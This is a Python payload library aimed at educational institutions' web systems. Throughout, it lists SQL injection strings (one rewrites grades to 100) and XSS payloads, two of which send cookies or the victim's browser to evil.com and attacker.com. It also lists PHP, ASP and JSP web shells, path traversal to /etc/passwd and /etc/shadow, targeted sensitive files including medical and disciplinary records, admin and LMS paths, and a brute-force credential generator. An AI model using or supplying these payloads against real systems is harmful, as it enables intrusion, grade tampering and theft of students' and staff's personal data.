"""
🎯 Educational Institution Specific Security Payloads
Advanced payloads tailored for academic environments
"""

# SQL Injection payloads for educational databases
SQL_PAYLOADS = {
    'student_data': [
        "' OR '1'='1' --",
        "'; SELECT * FROM students; --",
        "' UNION SELECT student_id, name, email FROM students --",
        "' UNION SELECT rollno, name, grade FROM results --",
        "' OR student_id LIKE '%' --",
        "admin'--",
        "' OR 1=1#",
        "' UNION SELECT username, password FROM admin --",
        "' UNION SELECT faculty_id, name, department FROM faculty --",
        "' UNION SELECT * FROM admission_data --"
    ],
    'grade_system': [
        "' OR grade > 0 --",
        "' UNION SELECT * FROM marks --",
        "' UNION SELECT student_id, subject, marks FROM grades --",
        "'; UPDATE grades SET marks=100 WHERE student_id=1; --",
        "' OR subject LIKE '%' --"
    ],
    'library_system': [
        "' UNION SELECT * FROM books --",
        "' UNION SELECT isbn, title, author FROM library --",
        "' OR book_id > 0 --",
        "'; SELECT * FROM issued_books; --"
    ]
}

# XSS payloads for educational portals
XSS_PAYLOADS = {
    'student_portal': [
        "<script>alert('Student Portal XSS')</script>",
        "<img src=x onerror=alert('Vulnerable Student System')>",
        "<iframe src=javascript:alert('Student Data Exposed')></iframe>",
        "javascript:alert('Student Portal Compromised')",
        "<svg onload=alert('XSS in Academic System')>",
        "<script>document.location='http://evil.com/steal.php?cookie='+document.cookie</script>"
    ],
    'faculty_portal': [
        "<script>alert('Faculty System XSS')</script>",
        "<img src=x onerror=alert('Faculty Portal Vulnerable')>",
        "javascript:alert('Grade System Compromised')",
        "<script>alert('Access to all student data')</script>"
    ],
    'admin_panel': [
        "<script>alert('Admin Panel XSS')</script>",
        "<img src=x onerror=alert('Administrative System Breach')>",
        "<script>window.location='http://attacker.com/admin_stolen.php'</script>"
    ]
}

# File upload payloads
FILE_UPLOAD_PAYLOADS = {
    'php_shells': [
        "<?php system($_GET['cmd']); ?>",
        "<?php eval($_POST['code']); ?>",
        "<?php phpinfo(); ?>",
        "<?php echo shell_exec($_GET['cmd']); ?>",
        "<?php file_get_contents('/etc/passwd'); ?>"
    ],
    'asp_shells': [
        "<%eval request('cmd')%>",
        "<%=CreateObject('WScript.Shell').Exec(Request('cmd')).StdOut.ReadAll()%>"
    ],
    'jsp_shells': [
        "<%Runtime.getRuntime().exec(request.getParameter('cmd'));%>",
        "<%=System.getProperty('user.dir')%>"
    ]
}

# Directory traversal payloads for educational systems
DIRECTORY_TRAVERSAL_PAYLOADS = [
    '../../../etc/passwd',
    '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
    '../../../var/www/html/config.php',
    '../../../opt/lampp/etc/httpd.conf',
    '....//....//....//etc/passwd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
    '..%252f..%252f..%252fetc%252fpasswd',
    '../../../etc/shadow',
    '../../../var/log/apache2/access.log',
    '../../../var/log/mysql/mysql.log'
]

# Educational-specific sensitive files
EDUCATIONAL_SENSITIVE_FILES = [
    'student_database.sql',
    'faculty_records.sql',
    'admission_data.xlsx',
    'grade_records.xlsx',
    'attendance_data.csv',
    'scholarship_data.sql',
    'placement_records.xlsx',
    'alumni_database.sql',
    'fee_structure.xlsx',
    'hostel_records.sql',
    'library_database.sql',
    'research_projects.sql',
    'thesis_submissions/',
    'faculty_salary.xlsx',
    'student_personal_info.sql',
    'medical_records.sql',
    'disciplinary_records.sql',
    'examination_papers/',
    'answer_sheets/',
    'evaluation_sheets.xlsx'
]

# Admin panel detection for educational institutions
EDUCATIONAL_ADMIN_PATHS = [
    '/student-admin/',
    '/faculty-admin/',
    '/academic-admin/',
    '/admission-admin/',
    '/exam-admin/',
    '/library-admin/',
    '/hostel-admin/',
    '/placement-admin/',
    '/alumni-admin/',
    '/research-admin/',
    '/hr-admin/',
    '/finance-admin/',
    '/accounts-admin/',
    '/scholarship-admin/',
    '/transport-admin/',
    '/canteen-admin/',
    '/sports-admin/',
    '/cultural-admin/',
    '/medical-admin/'
]

# LMS and Educational Platform specific paths
LMS_PATHS = [
    '/moodle/',
    '/blackboard/',
    '/canvas/',
    '/schoology/',
    '/edmodo/',
    '/brightspace/',
    '/sakai/',
    '/olat/',
    '/claroline/',
    '/ilias/',
    '/chamilo/',
    '/dokeos/',
    '/atutor/',
    '/totara/',
    '/mahara/'
]

# Common educational institution usernames
EDUCATIONAL_USERNAMES = [
    'admin',
    'administrator',
    'student',
    'faculty',
    'staff',
    'teacher',
    'professor',
    'principal',
    'dean',
    'registrar',
    'librarian',
    'academic',
    'admission',
    'exam',
    'result',
    'grade',
    'scholarship',
    'placement',
    'alumni',
    'research',
    'hr',
    'finance',
    'accounts'
]

# Common passwords for educational institutions
EDUCATIONAL_PASSWORDS = [
    'admin',
    'password',
    '123456',
    'admin123',
    'password123',
    'student',
    'faculty',
    'college',
    'university',
    'academic',
    'education',
    'school',
    'campus',
    'learning',
    'knowledge',
    'student123',
    'faculty123',
    'admin@123',
    'college123',
    'university123'
]

def get_sql_payloads(context='general'):
    """Get SQL injection payloads for specific context"""
    if context in SQL_PAYLOADS:
        return SQL_PAYLOADS[context]
    return SQL_PAYLOADS['student_data']

def get_xss_payloads(context='general'):
    """Get XSS payloads for specific context"""
    if context in XSS_PAYLOADS:
        return XSS_PAYLOADS[context]
    return XSS_PAYLOADS['student_portal']

def get_file_upload_payloads(technology='php'):
    """Get file upload payloads for specific technology"""
    tech_key = f"{technology}_shells"
    if tech_key in FILE_UPLOAD_PAYLOADS:
        return FILE_UPLOAD_PAYLOADS[tech_key]
    return FILE_UPLOAD_PAYLOADS['php_shells']

def get_credential_combinations():
    """Get username/password combinations for educational institutions"""
    combinations = []
    for username in EDUCATIONAL_USERNAMES[:10]:  # Limit to avoid too many requests
        for password in EDUCATIONAL_PASSWORDS[:5]:
            combinations.append((username, password))
    return combinations
